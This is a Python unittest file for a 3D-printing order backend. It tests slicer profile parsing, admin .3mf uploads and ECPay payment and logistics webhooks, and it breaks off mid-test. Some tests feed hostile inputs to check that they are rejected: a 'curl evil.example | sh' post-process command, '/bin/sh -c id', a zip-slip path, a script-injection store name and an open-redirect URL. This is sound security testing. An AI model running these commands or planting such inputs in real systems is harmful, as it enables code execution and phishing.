"""
CloudPrint Backend — 模組拆分與核心功能自動化測試 (零額外依賴，內建 unittest 即可執行)

執行方式（於 cloudprint-backend 目錄下）：
    python3 -m unittest discover -s tests -v
或直接執行：
    python3 tests/test_smoke.py
"""

from __future__ import annotations

import io
import json
from pathlib import Path
import sys
import tempfile
import unittest
from unittest import mock
import urllib.parse
import zipfile

# 確保直接執行 `python3 tests/test_smoke.py` 時可找到 `app` 套件
BACKEND_ROOT = Path(__file__).resolve().parent.parent
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from fastapi.testclient import TestClient

from app.api.v1 import admin as admin_router_mod
from app.api.v1 import printer as printer_router_mod
from app.commerce import router as commerce_router_mod
from app.commerce.providers import ecpay as ecpay_mod
from app.config import settings
from app.main import app
from app.services.core import runtime_config as runtime_config_mod
from app.services.orders import store as order_store_mod
from app.services.orders.store import LocalOrderStore
from app.services.printer import camera_auth, dispatcher as print_dispatcher
from app.services.printer.moonraker import PrinterState, PrinterTelemetry
from app.services.slicing import gcode_metadata, profiles as slicer_profiles, slicer
from app.services.core.runtime_config import RuntimeConfigStore


def _make_sample_3mf_bytes(overrides: dict | None = None, extra_zip_entry: tuple[str, bytes] | None = None) -> bytes:
    """建立記憶體內的最小合法 .3mf 測試設定檔。"""
    buf = io.BytesIO()
    project_cfg: dict = {
        "printer_settings_id": "Creality Ender-3 V3 KE 0.4 nozzle",
        "print_settings_id": "0.20mm Standard @Creality Ender3V3KE",
        "filament_settings_id": ["Creality Generic PLA"],
        "filament_type": ["PLA"],
        "filament_colour": ["#DF6B4E"],
        "filament_vendor": ["Creality"],
        "filament_density": ["1.24"],
        "layer_height": "0.2",
        "sparse_infill_density": "15%",
        "nozzle_diameter": ["0.4"],
        "curr_bed_type": "Textured PEI Plate",
        "nozzle_temperature": ["215"],
        "hot_plate_temp": ["60"],
        "printable_area": ["0x0", "220x0", "220x220", "0x220"],
        "printable_height": "240",
    }
    if overrides:
        for k, v in overrides.items():
            if v is None:
                project_cfg.pop(k, None)
            else:
                project_cfg[k] = v
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("Metadata/project_settings.config", json.dumps(project_cfg))
        if extra_zip_entry:
            zf.writestr(extra_zip_entry[0], extra_zip_entry[1])
    return buf.getvalue()


class TestSlicerModulesSplit(unittest.TestCase):
    """驗證 slicer.py 拆分後的 slicer_profiles 與 gcode_metadata 模組及向下相容匯出。"""

    def test_backward_compatible_reexports(self) -> None:
        self.assertIs(slicer.ThreeMFProfile, slicer_profiles.ThreeMFProfile)
        self.assertIs(slicer.ProfileManager, slicer_profiles.ProfileManager)
        self.assertIs(slicer.profile_manager, slicer_profiles.profile_manager)
        self.assertIs(slicer.load_3mf_profile, slicer_profiles.load_3mf_profile)
        self.assertIs(slicer.SliceResult, gcode_metadata.SliceResult)
        self.assertIs(slicer.parse_gcode_metadata, gcode_metadata.parse_gcode_metadata)
        self.assertIs(slicer.calculate_price, gcode_metadata.calculate_price)

    def test_parse_3mf_bytes_extracts_material_and_specs(self) -> None:
        raw_3mf = _make_sample_3mf_bytes()
        prof = slicer_profiles._parse_3mf_bytes(raw_3mf, "ender3_pla_test", Path("/tmp/ender3_pla_test.3mf"))
        self.assertEqual(prof.profile_id, "ender3_pla_test")
        self.assertEqual(prof.filament_type, "PLA")
        self.assertEqual(prof.filament_name, "Creality Generic PLA")
        self.assertEqual(prof.filament_color, "#DF6B4E")
        self.assertEqual(prof.filament_vendor, "Creality")
        self.assertAlmostEqual(prof.filament_density, 1.24)
        self.assertAlmostEqual(prof.layer_height, 0.2)
        self.assertEqual(prof.infill_density, "15%")
        self.assertAlmostEqual(prof.nozzle_diameter, 0.4)
        self.assertEqual(prof.build_volume, (220.0, 220.0, 240.0))
        self.assertEqual(len(prof.config_hash), 8)

    def test_parse_3mf_rejects_post_process_zip_slip_and_missing_fields(self) -> None:
        with self.assertRaises(slicer_profiles.SlicerProfileError) as ctx_pp:
            slicer_profiles._parse_3mf_bytes(
                _make_sample_3mf_bytes({"post_process": ["/bin/sh -c id"]}),
                "bad_pp",
                Path("/tmp/bad_pp.3mf"),
            )
        self.assertEqual(ctx_pp.exception.code, "UNSAFE_3MF_PROFILE")

        with self.assertRaises(slicer_profiles.SlicerProfileError) as ctx_slip:
            slicer_profiles._parse_3mf_bytes(
                _make_sample_3mf_bytes(extra_zip_entry=("../evil.txt", b"x")),
                "bad_slip",
                Path("/tmp/bad_slip.3mf"),
            )
        self.assertEqual(ctx_slip.exception.code, "UNSAFE_3MF_PROFILE")

        with self.assertRaises(slicer_profiles.SlicerProfileError) as ctx_missing:
            slicer_profiles._parse_3mf_bytes(
                _make_sample_3mf_bytes({"nozzle_temperature": None}),
                "missing_temp",
                Path("/tmp/missing_temp.3mf"),
            )
        self.assertEqual(ctx_missing.exception.code, "INVALID_3MF_PROFILE")

    def test_parse_gcode_metadata_and_time_formatting(self) -> None:
        self.assertEqual(gcode_metadata.parse_time_string("1h 30m 15s"), 5415)
        self.assertEqual(gcode_metadata.format_time_human(5415), "1 小時 30 分鐘")

        with tempfile.NamedTemporaryFile("w", suffix=".gcode", encoding="utf-8", delete=False) as tf:
            tf.write("G28\nG1 X10 Y10\n; filament used [g] = 34.8\n; estimated printing time (normal mode) = 1h 12m 5s\n")
            gcode_path = Path(tf.name)

        try:
            weight_g, time_sec = gcode_metadata.parse_gcode_metadata(gcode_path)
            self.assertAlmostEqual(weight_g, 34.8)
            self.assertEqual(time_sec, 4325)
        finally:
            gcode_path.unlink(missing_ok=True)

    def test_multi_stl_build_command_and_plate_overflow_guard(self) -> None:
        raw_3mf = _make_sample_3mf_bytes()
        prof = slicer_profiles._parse_3mf_bytes(raw_3mf, "ender3_pla_test", Path("/tmp/ender3_pla_test.3mf"))
        with tempfile.TemporaryDirectory() as tmpdir:
            out_dir = Path(tmpdir)
            stl_a = out_dir / "part_a.stl"
            stl_b = out_dir / "part_b.stl"
            stl_a.write_bytes(b"solid a\nendsolid a\n")
            stl_b.write_bytes(b"solid b\nendsolid b\n")

            cmd = slicer.slicer_service._build_command(
                [stl_a, stl_b],
                out_dir,
                profile=prof,
                orientation="ground_largest",
            )
            self.assertIn("--arrange", cmd)
            arrange_idx = cmd.index("--arrange")
            self.assertEqual(cmd[arrange_idx + 1], "1")
            self.assertIn("--align-to-y-axis=0", cmd)
            self.assertIn("--allow-rotations=0", cmd)
            self.assertIn("--ground-largest-face", cmd)
            self.assertEqual(cmd[-2], str(stl_a.resolve()))
            self.assertEqual(cmd[-1], str(stl_b.resolve()))

            # 若自動排盤溢出至第 2 盤 (產生 plate_1.gcode 與 plate_2.gcode)，應拋出 SliceFailedError
            (out_dir / "plate_1.gcode").write_text("G28\n", encoding="utf-8")
            (out_dir / "plate_2.gcode").write_text("G28\n", encoding="utf-8")
            with self.assertRaises(slicer.SliceFailedError) as ctx:
                slicer.slicer_service._find_gcode(out_dir, stl_a)
            self.assertIn("plate overflow", (ctx.exception.stderr or "").lower())

    def test_strength_preset_overrides_whitelist(self) -> None:
        raw_3mf = _make_sample_3mf_bytes({"wall_loops": "2", "sparse_infill_density": "10%"})
        prof = slicer_profiles._parse_3mf_bytes(raw_3mf, "ender3_pla_test", Path("/tmp/ender3_pla_test.3mf"))

        self.assertEqual(slicer.normalize_strength("durable"), "durable")
        self.assertEqual(slicer.normalize_strength("STRONG"), "strong")
        self.assertEqual(slicer.normalize_strength("invalid_hack"), "standard")

        std_cfg = json.loads(slicer.apply_strength_overrides(prof.cli_settings_json, "standard").decode("utf-8"))
        self.assertEqual(std_cfg["wall_loops"], "2")
        self.assertEqual(std_cfg["sparse_infill_density"], "10%")

        durable_cfg = json.loads(slicer.apply_strength_overrides(prof.cli_settings_json, "durable").decode("utf-8"))
        self.assertEqual(durable_cfg["wall_loops"], "3")
        self.assertEqual(durable_cfg["sparse_infill_density"], "25%")

        strong_cfg = json.loads(slicer.apply_strength_overrides(prof.cli_settings_json, "strong").decode("utf-8"))
        self.assertEqual(strong_cfg["wall_loops"], "4")
        self.assertEqual(strong_cfg["sparse_infill_density"], "40%")


class TestRuntimeConfigStore(unittest.TestCase):
    """驗證 RuntimeConfigStore 的持久化、欄位邊界保護與動態計價。"""

    def test_store_persistence_and_update(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            cfg_file = Path(tmpdir) / "runtime_config.json"
            store = RuntimeConfigStore(file_path=cfg_file)

            store.set_active_profile_id("petg_pro")
            self.assertEqual(store.get_active_profile_id(), "petg_pro")

            store.update(
                {
                    "pricing": {
                        "price_per_gram": 4,
                        "price_per_hour": 25,
                        "min_print_fee": 100,
                        "cvs_shipping_fee": 60,
                        "free_shipping_threshold": 300,
                    },
                    "coupons": [
                        {"code": "test50", "discount": 50, "description": "測試折 50", "enabled": True},
                    ],
                }
            )

            reloaded = RuntimeConfigStore(file_path=cfg_file)
            self.assertEqual(reloaded.get_active_profile_id(), "petg_pro")
            self.assertEqual(reloaded.get_pricing()["price_per_gram"], 4)
            self.assertEqual(reloaded.get_pricing()["price_per_hour"], 25)
            self.assertEqual(reloaded.get_pricing()["free_shipping_threshold"], 300)
            self.assertNotIn("myship_shipping_fee", reloaded.get_pricing())
            self.assertNotIn("myship_craft_fee", reloaded.get_pricing())
            coupons = reloaded.get_coupons()
            self.assertEqual(len(coupons), 1)
            self.assertEqual(coupons[0]["code"], "TEST50")


class TestPrinterAndCameraSplit(unittest.TestCase):
    """驗證 printer.py 拆分後的 camera_auth 與 print_dispatcher 模組。"""

    def test_camera_ticket_single_use_lifecycle(self) -> None:
        ticket = camera_auth.issue_camera_ticket()
        self.assertTrue(camera_auth.consume_camera_ticket(ticket))
        # 單次票券不可重複核銷
        self.assertFalse(camera_auth.consume_camera_ticket(ticket))

    def test_telemetry_masking_and_serialization(self) -> None:
        raw = PrinterTelemetry(
            nozzle_temp=210.0,
            nozzle_target=215.0,
            bed_temp=60.0,
            bed_target=60.0,
            state=PrinterState.PRINTING,
            filename="a1b2c3d4e5f6.gcode",
            progress=0.425,
            print_duration=300.0,
            is_connected=True,
            error_message="Failed on 192.168.1.88:7125 at /Users/admin/secret/path",
        )
        serialized = print_dispatcher.telemetry_to_dict(raw)
        self.assertEqual(serialized["filename"], "model_print.gcode")
        self.assertEqual(serialized["progress"], 42.5)
        self.assertNotIn("192.168.1.88", serialized["error_message"])
        self.assertNotIn("/Users/admin", serialized["error_message"])
        self.assertIn("[LAN_DEVICE]", serialized["error_message"])
        self.assertIn("[INTERNAL_PATH]", serialized["error_message"])

    def test_printer_and_admin_imports_decoupled(self) -> None:
        self.assertIs(printer_router_mod.execute_dispatch_next, print_dispatcher.execute_dispatch_next)
        self.assertIs(admin_router_mod.execute_dispatch_next, print_dispatcher.execute_dispatch_next)
        self.assertIs(printer_router_mod.issue_camera_ticket, camera_auth.issue_camera_ticket)


class TestFastAPIRoutesIntegration(unittest.TestCase):
    """透過 FastAPI TestClient 驗證核心 API 路由回應。"""

    @classmethod
    def setUpClass(cls) -> None:
        cls.client = TestClient(app)

    def test_health_endpoint(self) -> None:
        resp = self.client.get("/health")
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.json().get("status"), "ok")

    def test_public_site_config_endpoint(self) -> None:
        resp = self.client.get("/api/v1/site-config")
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self.assertIn("pricing", body)
        self.assertIn("commerce", body)
        self.assertIn("slicer", body)
        self.assertIn("camera", body)
        self.assertIn("operations", body)

    def test_validate_coupon_endpoint(self) -> None:
        headers = {"X-CloudPrint-Client": "1"}
        ok_resp = self.client.post("/api/v1/commerce/validate-coupon", json={"code": "welcome20"}, headers=headers)
        self.assertEqual(ok_resp.status_code, 200)
        self.assertTrue(ok_resp.json().get("valid"))
        self.assertEqual(ok_resp.json().get("code"), "WELCOME20")

        bad_resp = self.client.post("/api/v1/commerce/validate-coupon", json={"code": "NOT_EXIST_99"}, headers=headers)
        self.assertEqual(bad_resp.status_code, 200)
        self.assertFalse(bad_resp.json().get("valid"))


class TestAdminProfileUploadAndDefaults(unittest.TestCase):
    """驗證無預設值寫死與管理員 .3mf 上傳／啟用／刪除流程及安全檢查。"""

    def test_unconfigured_site_config_and_admin_3mf_lifecycle(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_root = Path(tmpdir)
            custom_dir = tmp_root / "custom_profiles"
            custom_dir.mkdir(parents=True, exist_ok=True)

            isolated_store = RuntimeConfigStore(file_path=tmp_root / "runtime_config.json")
            isolated_pm = slicer_profiles.ProfileManager()

            with (
                mock.patch.object(settings, "custom_profiles_dir", str(custom_dir)),
                mock.patch.object(settings, "orca_active_profile", ""),
                mock.patch.object(settings, "admin_token", "test-admin-secret-token"),
                mock.patch.object(settings, "remote_slicer_url", ""),
                mock.patch.object(slicer_profiles, "runtime_config", isolated_store),
                mock.patch.object(slicer_profiles, "profile_manager", isolated_pm),
                mock.patch.object(admin_router_mod, "runtime_config", isolated_store),
                mock.patch.object(admin_router_mod, "profile_manager", isolated_pm),
                mock.patch.object(runtime_config_mod, "runtime_config", isolated_store),
                mock.patch("app.api.v1.router.runtime_config", isolated_store),
                mock.patch("app.api.v1.router.profile_manager", isolated_pm),
                mock.patch("app.api.v1.router.load_3mf_profile", isolated_pm.get_profile),
            ):
                client = TestClient(app)

                # 1. 未上傳／未設定任何 3MF 時，不應回傳寫死的 Creality / PLA / 220x220x240 假預設
                site_resp = client.get("/api/v1/site-config")
                self.assertEqual(site_resp.status_code, 200)
                site_body = site_resp.json()
                self.assertFalse(site_body["slicer"]["configured"])
                self.assertIsNone(site_body["slicer"]["build_volume"])
                self.assertIsNone(site_body["slicer"]["nozzle_target"])
                self.assertEqual(site_body["hours"], "")
                self.assertEqual(site_body["location"], "")

                # 2. 未帶權限無法上傳
                raw_3mf = _make_sample_3mf_bytes({"printable_height": "245"})
                unauth_resp = client.post(
                    "/api/v1/admin/slicer/profiles",
                    files={"file": ("petg_custom.3mf", raw_3mf, "application/octet-stream")},
                )
                self.assertIn(unauth_resp.status_code, (401, 403))

                # 3. 含 post_process 惡意腳本的 .3mf 應被安全機制拒絕 (422)
                auth_headers = {"Authorization": "Bearer test-admin-secret-token"}
                malicious_3mf = _make_sample_3mf_bytes({"post_process": ["curl evil.example | sh"]})
                bad_upload = client.post(
                    "/api/v1/admin/slicer/profiles",
                    headers=auth_headers,
                    files={"file": ("malicious.3mf", malicious_3mf, "application/octet-stream")},
                )
                self.assertEqual(bad_upload.status_code, 422)

                # 4. 上傳合法 3MF 並立即啟用，site-config 應反映真實數值 (Z=245)
                ok_upload = client.post(
                    "/api/v1/admin/slicer/profiles",
                    headers=auth_headers,
                    files={"file": ("petg_custom.3mf", raw_3mf, "application/octet-stream")},
                    data={"profile_id": "custom_245", "set_active": "true"},
                )
                self.assertEqual(ok_upload.status_code, 200)
                self.assertEqual(ok_upload.json()["active_profile_id"], "custom_245")

                site_after = client.get("/api/v1/site-config").json()
                self.assertTrue(site_after["slicer"]["configured"])
                self.assertEqual(site_after["slicer"]["build_volume"]["z"], 245.0)

                # 5. 無法刪除目前正在啟用的設定檔 (409)
                del_active = client.delete(
                    "/api/v1/admin/slicer/profiles/custom_245",
                    headers=auth_headers,
                )
                self.assertEqual(del_active.status_code, 409)

                # 6. 上傳第二份並切換啟用後，即可刪除第一份
                second_upload = client.post(
                    "/api/v1/admin/slicer/profiles",
                    headers=auth_headers,
                    files={"file": ("second.3mf", _make_sample_3mf_bytes(), "application/octet-stream")},
                    data={"set_active": "true"},
                )
                self.assertEqual(second_upload.status_code, 200)
                del_old = client.delete(
                    "/api/v1/admin/slicer/profiles/custom_245",
                    headers=auth_headers,
                )
                self.assertEqual(del_old.status_code, 200)
                self.assertFalse((custom_dir / "custom_245.3mf").exists())

                # 7. 多機台依機型獨立綁定 3MF（不互相覆蓋），且被任一機台綁定中不可刪除 (409)
                isolated_store.upsert_printer(
                    {
                        "id": "ender_a",
                        "name": "Ender-3 Main",
                        "driver": "moonraker",
                        "host": "http://192.168.0.156:7125",
                        "profile_ids": ["second"],
                        "is_default": True,
                    },
                    is_create=True,
                )
                isolated_store.upsert_printer(
                    {
                        "id": "bambu_a1",
                        "name": "Bambu A1 Mini",
                        "driver": "bambu_bridge",
                        "host": "http://127.0.0.1:8090",
                        "profile_ids": [],
                        "is_default": False,
                    },
                    is_create=True,
                )
                bambu_upload = client.post(
                    "/api/v1/admin/slicer/profiles",
                    headers=auth_headers,
                    files={"file": ("bambu_a1m.3mf", _make_sample_3mf_bytes({"printable_height": "180"}), "application/octet-stream")},
                    data={"profile_id": "bambu_a1m", "printer_id": "bambu_a1"},
                )
                self.assertEqual(bambu_upload.status_code, 200, bambu_upload.text)
                self.assertEqual(isolated_store.get_printer("bambu_a1")["profile_ids"], ["bambu_a1m"])
                self.assertEqual(isolated_store.get_printer("ender_a")["profile_ids"], ["second"])
                # 非預設機台綁定不應篡改全域保底設定檔
                self.assertEqual(bambu_upload.json()["active_profile_id"], "second")

                # 被 bambu_a1 綁定中的 bambu_a1m 應受 409 保護不可刪除
                del_bound = client.delete(
                    "/api/v1/admin/slicer/profiles/bambu_a1m",
                    headers=auth_headers,
                )
                self.assertEqual(del_bound.status_code, 409)

                # 改綁至 second 後即可正常刪除 bambu_a1m
                rebind = client.post(
                    "/api/v1/admin/slicer/profiles/second/activate",
                    headers=auth_headers,
                    json={"printer_id": "bambu_a1"},
                )
                self.assertEqual(rebind.status_code, 200, rebind.text)
                self.assertEqual(isolated_store.get_printer("bambu_a1")["profile_ids"], ["second"])
                del_unbound = client.delete(
                    "/api/v1/admin/slicer/profiles/bambu_a1m",
                    headers=auth_headers,
                )
                self.assertEqual(del_unbound.status_code, 200)


class TestECPayCreditFlow(unittest.TestCase):
    """驗證綠界 Credit 單一物流（7-11 店到店）完整結帳、重新付款、Webhook 核銷與主動對帳。"""

    def _build_webhook_payload(self, params: dict) -> bytes:
        signed = dict(params)
        signed["CheckMacValue"] = ecpay_mod.compute_check_mac_value(
            signed,
            ecpay_mod._STAGE_PAYMENT_HASH_KEY,
            ecpay_mod._STAGE_PAYMENT_HASH_IV,
            encrypt_type=1,
        )
        return urllib.parse.urlencode(signed).encode("utf-8")

    def test_check_mac_value_and_utf8_signature(self) -> None:
        params = {
            "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
            "MerchantTradeNo": "CP20261116TEST001",
            "RtnCode": "1",
            "RtnMsg": "付款成功",
            "TradeAmt": "140",
            "TradeNo": "26111600001234",
        }
        mac1 = ecpay_mod.compute_check_mac_value(
            params,
            ecpay_mod._STAGE_PAYMENT_HASH_KEY,
            ecpay_mod._STAGE_PAYMENT_HASH_IV,
            encrypt_type=1,
        )
        mac2 = ecpay_mod.compute_check_mac_value(
            dict(reversed(list(params.items()))),
            ecpay_mod._STAGE_PAYMENT_HASH_KEY,
            ecpay_mod._STAGE_PAYMENT_HASH_IV,
            encrypt_type=1,
        )
        self.assertEqual(mac1, mac2)
        self.assertEqual(len(mac1), 64)

    def test_checkout_repay_webhook_and_sync_payment(self) -> None:
        client = TestClient(app)

        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_path = Path(tmpdir)
            out_dir = tmp_path / "output"
            out_dir.mkdir(parents=True, exist_ok=True)
            gcode_name = "a1b2c3d4e5f6.gcode"
            gcode_path = out_dir / gcode_name
            gcode_path.write_text(
                "G28\nG1 X10 Y10 F1200\n"
                "; filament used [g] = 25.0\n"
                "; estimated printing time (normal mode) = 1h 0m 0s\n",
                encoding="utf-8",
            )

            cfg_store = RuntimeConfigStore(file_path=tmp_path / "runtime_config.json")
            cfg_store.update(
                {
                    "pricing": {
                        "price_per_gram": 3,
                        "price_per_hour": 30,
                        "min_print_fee": 80,
                        "cvs_shipping_fee": 60,
                        "free_shipping_threshold": 0,
                    },
                    "commerce": {
                        "payment_provider": "ecpay",
                        "logistics_provider": "mock",
                        "ecpay_test_mode": True,
                        "ecpay_payment_methods": "Credit",
                    },
                }
            )
            with (
                mock.patch.object(order_store_mod, "DATA_DIR", tmp_path),
                mock.patch.object(order_store_mod, "ORDERS_FILE", tmp_path / "orders.json"),
            ):
                orders_store = LocalOrderStore()

            with (
                mock.patch.object(order_store_mod, "DATA_DIR", tmp_path),
                mock.patch.object(order_store_mod, "ORDERS_FILE", tmp_path / "orders.json"),
                mock.patch.object(settings, "admin_token", "test-admin-secret-token"),
                mock.patch.object(settings, "public_frontend_url", "https://cloudprint.example.com"),
                mock.patch.object(settings, "public_backend_url", "https://api.example.com"),
                mock.patch.object(
                    commerce_router_mod,
                    "resolve_or_download_gcode",
                    new=mock.AsyncMock(return_value=gcode_path),
                ),
                mock.patch.object(runtime_config_mod, "runtime_config", cfg_store),
                mock.patch.object(commerce_router_mod, "runtime_config", cfg_store),
                mock.patch.object(admin_router_mod, "runtime_config", cfg_store),
                mock.patch.object(commerce_router_mod, "order_store", orders_store),
                mock.patch.object(admin_router_mod, "order_store", orders_store),
            ):
                # 1. 建立結帳訂單（單一 7-11 店到店 + 綠界信用卡）
                checkout_resp = client.post(
                    "/api/v1/commerce/checkout",
                    headers={"X-CloudPrint-Client": "1"},
                    json={
                        "gcode_filename": gcode_name,
                        "shipping_method": "cvs",
                        "customer_name": "林測試",
                        "customer_phone": "0912345678",
                        "customer_email": "test@example.com",
                        "shipping_store_name": "台科門市",
                        "shipping_store_id": "131386",
                        "shipping_store_address": "台北市大安區基隆路四段43號",
                    },
                )
                self.assertEqual(checkout_resp.status_code, 200)
                checkout_body = checkout_resp.json()
                self.assertEqual(checkout_body["action"], "form_post")
                self.assertEqual(checkout_body["status"], "pending_payment")
                self.assertEqual(checkout_body["provider"], "ecpay")
                self.assertEqual(checkout_body["pricing"]["shipping_cost"], 60)
                # 25g * 3 + 1h * 30 (NT$ 0.5/分) = 105 (> 80 起印費) + 60 運費 = 165
                self.assertEqual(checkout_body["pricing"]["total_price"], 165)
                self.assertEqual(checkout_body["form_fields"]["ChoosePayment"], "Credit")

                order_id = checkout_body["order_id"]
                access_token = checkout_body["access_token"]
                trade_no_1 = checkout_body["form_fields"]["MerchantTradeNo"]
                stored_order = orders_store.get(order_id)
                self.assertIsNotNone(stored_order)
                self.assertEqual(stored_order["merchant_trade_no"], trade_no_1)
                self.assertEqual(stored_order["trade_attempts"], [trade_no_1])

                # 2. 重新發起付款：無 CSRF 標頭應回 403，錯誤 X-Order-Token 應回 404
                no_csrf_repay = client.post(f"/api/v1/commerce/orders/{order_id}/repay")
                self.assertEqual(no_csrf_repay.status_code, 403)
                bad_repay = client.post(
                    f"/api/v1/commerce/orders/{order_id}/repay",
                    headers={"X-Order-Token": "wrong-token", "X-CloudPrint-Client": "1"},
                )
                self.assertEqual(bad_repay.status_code, 404)

                repay_resp = client.post(
                    f"/api/v1/commerce/orders/{order_id}/repay",
                    headers={"X-Order-Token": access_token, "X-CloudPrint-Client": "1"},
                )
                self.assertEqual(repay_resp.status_code, 200)
                repay_body = repay_resp.json()
                trade_no_2 = repay_body["form_fields"]["MerchantTradeNo"]
                self.assertNotEqual(trade_no_1, trade_no_2)
                self.assertEqual(orders_store.get(order_id)["trade_attempts"], [trade_no_1, trade_no_2])

                # 3. Webhook 驗證：CheckMacValue 錯誤 -> 400
                bad_mac_resp = client.post(
                    "/api/v1/commerce/webhook/ecpay",
                    content=b"MerchantID=3002607&MerchantTradeNo=" + trade_no_2.encode() + b"&RtnCode=1&CheckMacValue=INVALID",
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(bad_mac_resp.status_code, 400)

                # 4. 非測試模式：未設正式金鑰時 Fail-Closed 回 503（絕不降級至 Stage）；設妥正式金鑰後收到 SimulatePaid=1 應忽略
                cfg_store.update({"commerce": {"ecpay_test_mode": False}})
                with (
                    mock.patch.object(ecpay_mod.ecpay_settings, "ecpay_merchant_id", ""),
                    mock.patch.object(ecpay_mod.ecpay_settings, "ecpay_hash_key", ""),
                    mock.patch.object(ecpay_mod.ecpay_settings, "ecpay_hash_iv", ""),
                ):
                    no_keys_repay = client.post(
                        f"/api/v1/commerce/orders/{order_id}/repay",
                        headers={"X-Order-Token": access_token, "X-CloudPrint-Client": "1"},
                    )
                    self.assertEqual(no_keys_repay.status_code, 503)

                with (
                    mock.patch.object(ecpay_mod.ecpay_settings, "ecpay_merchant_id", ecpay_mod._STAGE_PAYMENT_MERCHANT_ID),
                    mock.patch.object(ecpay_mod.ecpay_settings, "ecpay_hash_key", ecpay_mod._STAGE_PAYMENT_HASH_KEY),
                    mock.patch.object(ecpay_mod.ecpay_settings, "ecpay_hash_iv", ecpay_mod._STAGE_PAYMENT_HASH_IV),
                ):
                    # MerchantID 不符 -> 400
                    wrong_mid_resp = client.post(
                        "/api/v1/commerce/webhook/ecpay",
                        content=b"MerchantID=9999999&MerchantTradeNo=" + trade_no_2.encode() + b"&RtnCode=1&CheckMacValue=ABC",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                    )
                    self.assertEqual(wrong_mid_resp.status_code, 400)
                    self.assertEqual(wrong_mid_resp.text, "0|MerchantID Mismatch")

                    sim_payload = self._build_webhook_payload(
                        {
                            "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                            "MerchantTradeNo": trade_no_2,
                            "RtnCode": "1",
                            "RtnMsg": "付款成功",
                            "TradeAmt": "165",
                            "TradeNo": "261116SIM0001",
                            "SimulatePaid": "1",
                        }
                    )
                    sim_resp = client.post(
                        "/api/v1/commerce/webhook/ecpay",
                        content=sim_payload,
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                    )
                    self.assertEqual(sim_resp.status_code, 200)
                    self.assertEqual(sim_resp.text, "1|OK")
                    self.assertEqual(orders_store.get(order_id)["status"], "pending_payment")
                cfg_store.update({"commerce": {"ecpay_test_mode": True}})

                # 4b. 7-11 電子地圖行動版 (device="1") 與 callback URL fragment 備援
                cfg_store.update({"commerce": {"logistics_provider": "ecpay"}})
                map_mobile = client.post(
                    "/api/v1/commerce/logistics/map",
                    headers={"X-CloudPrint-Client": "1"},
                    json={"sub_type": "UNIMARTC2C", "is_collection": "N", "device": "1"},
                )
                self.assertEqual(map_mobile.status_code, 200, map_mobile.text)
                self.assertEqual(map_mobile.json()["fields"]["Device"], "1")
                self.assertIn("callback_origin", map_mobile.json())
                map_cb = client.post(
                    "/api/v1/commerce/logistics/map/callback",
                    content=urllib.parse.urlencode(
                        {
                            "CVSStoreID": "131386",
                            "CVSStoreName": "台科門市</script><script>alert(1)</script>",
                            "CVSAddress": "台北市大安區",
                        }
                    ).encode("utf-8"),
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(map_cb.status_code, 200)
                self.assertIn("#cvs_store=", map_cb.text)
                self.assertNotIn("</script><script>alert(1)</script>", map_cb.text)
                self.assertIn("\\u003c/script\\u003e", map_cb.text)
                self.assertEqual(map_cb.headers.get("x-content-type-options"), "nosniff")

                # 4c. 訂單頁重選門市：return_path 經 ExtraData session 安全導回原訂單頁，並攔截開放重導向
                map_order = client.post(
                    "/api/v1/commerce/logistics/map",
                    headers={"X-CloudPrint-Client": "1"},
                    json={
                        "sub_type": "UNIMARTC2C",
                        "is_collection": "N",
                        "device": "1",
                        "return_path": "/order/CP20261219-abc123",
                    },
                )
                self.assertEqual(map_order.status_code, 200, map_order.text)
                order_extra = map_order.json()["fields"]["ExtraData"]
                self.assertTrue(order_extra)
                map_order_cb = client.post(
                    "/api/v1/commerce/logistics/map/callback",
                    content=urllib.parse.urlencode(
                        {
                            "CVSStoreID": "991182",
                            "CVSStoreName": "信義門市",
                            "CVSAddress": "台北市信義區",
                            "ExtraData": order_extra,
                        }
                    ).encode("utf-8"),
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(map_order_cb.status_code, 200)
                self.assertIn("/order/CP20261219-abc123#cvs_store=", map_order_cb.text)

                map_evil = client.post(
                    "/api/v1/commerce/logistics/map",
                    headers={"X-CloudPrint-Client": "1"},
                    json={
                        "sub_type": "UNIMARTC2C",
                        "is_collection": "N",
                        "device": "1",
                        "return_path": "//evil.example/phish",
                    },
                )
                self.assertEqual(map_evil.status_code, 200, map_evil.text)
                evil_extra = map_evil.json()["fields"]["ExtraData"]
                map_evil_cb = client.post(
                    "/api/v1/commerce/logistics/map/callback",
                    content=urllib.parse.urlencode(
                        {
                            "CVSStoreID": "991182",
                            "CVSStoreName": "信義門市",
                            "CVSAddress": "台北市信義區",
                            "ExtraData": evil_extra,
                        }
                    ).encode("utf-8"),
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(map_evil_cb.status_code, 200)
                self.assertNotIn("evil.example", map_evil_cb.text)
                self.assertIn("/checkout#cvs_store=", map_evil_cb.text)
                cfg_store.update({"commerce": {"logistics_provider": "mock"}})

                # 5. 舊的嘗試編號 (trade_no_1) 失敗回調不應覆蓋較新的 trade_no_2
                stale_fail_payload = self._build_webhook_payload(
                    {
                        "MerchantID": ecpay_mod._STAGE_PAYMENT_MERCHANT_ID,
                        "MerchantTradeNo": trade_no_1,
                        "RtnCode": "10100058",
                        "RtnMsg": "授權失敗",
                        "TradeAmt": "165",
                        "TradeNo": "261116FAIL01",
                        "SimulatePaid": "0",
                    }
                )
                stale_resp = client.post(
                    "/api/v1/commerce/webhook/ecpay",
                    content=stale_fail_payload,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                self.assertEqual(stale_resp.status_code, 200)
                self.assertEqual(orders_store.get(order_id)["status"], "pending_payment")

                # 6. 金額不符竄改保護 (TradeAmt=10 != 165 -> 400 拒絕放行)
                tamper_payload = self._build_webhook_payload(
                    {
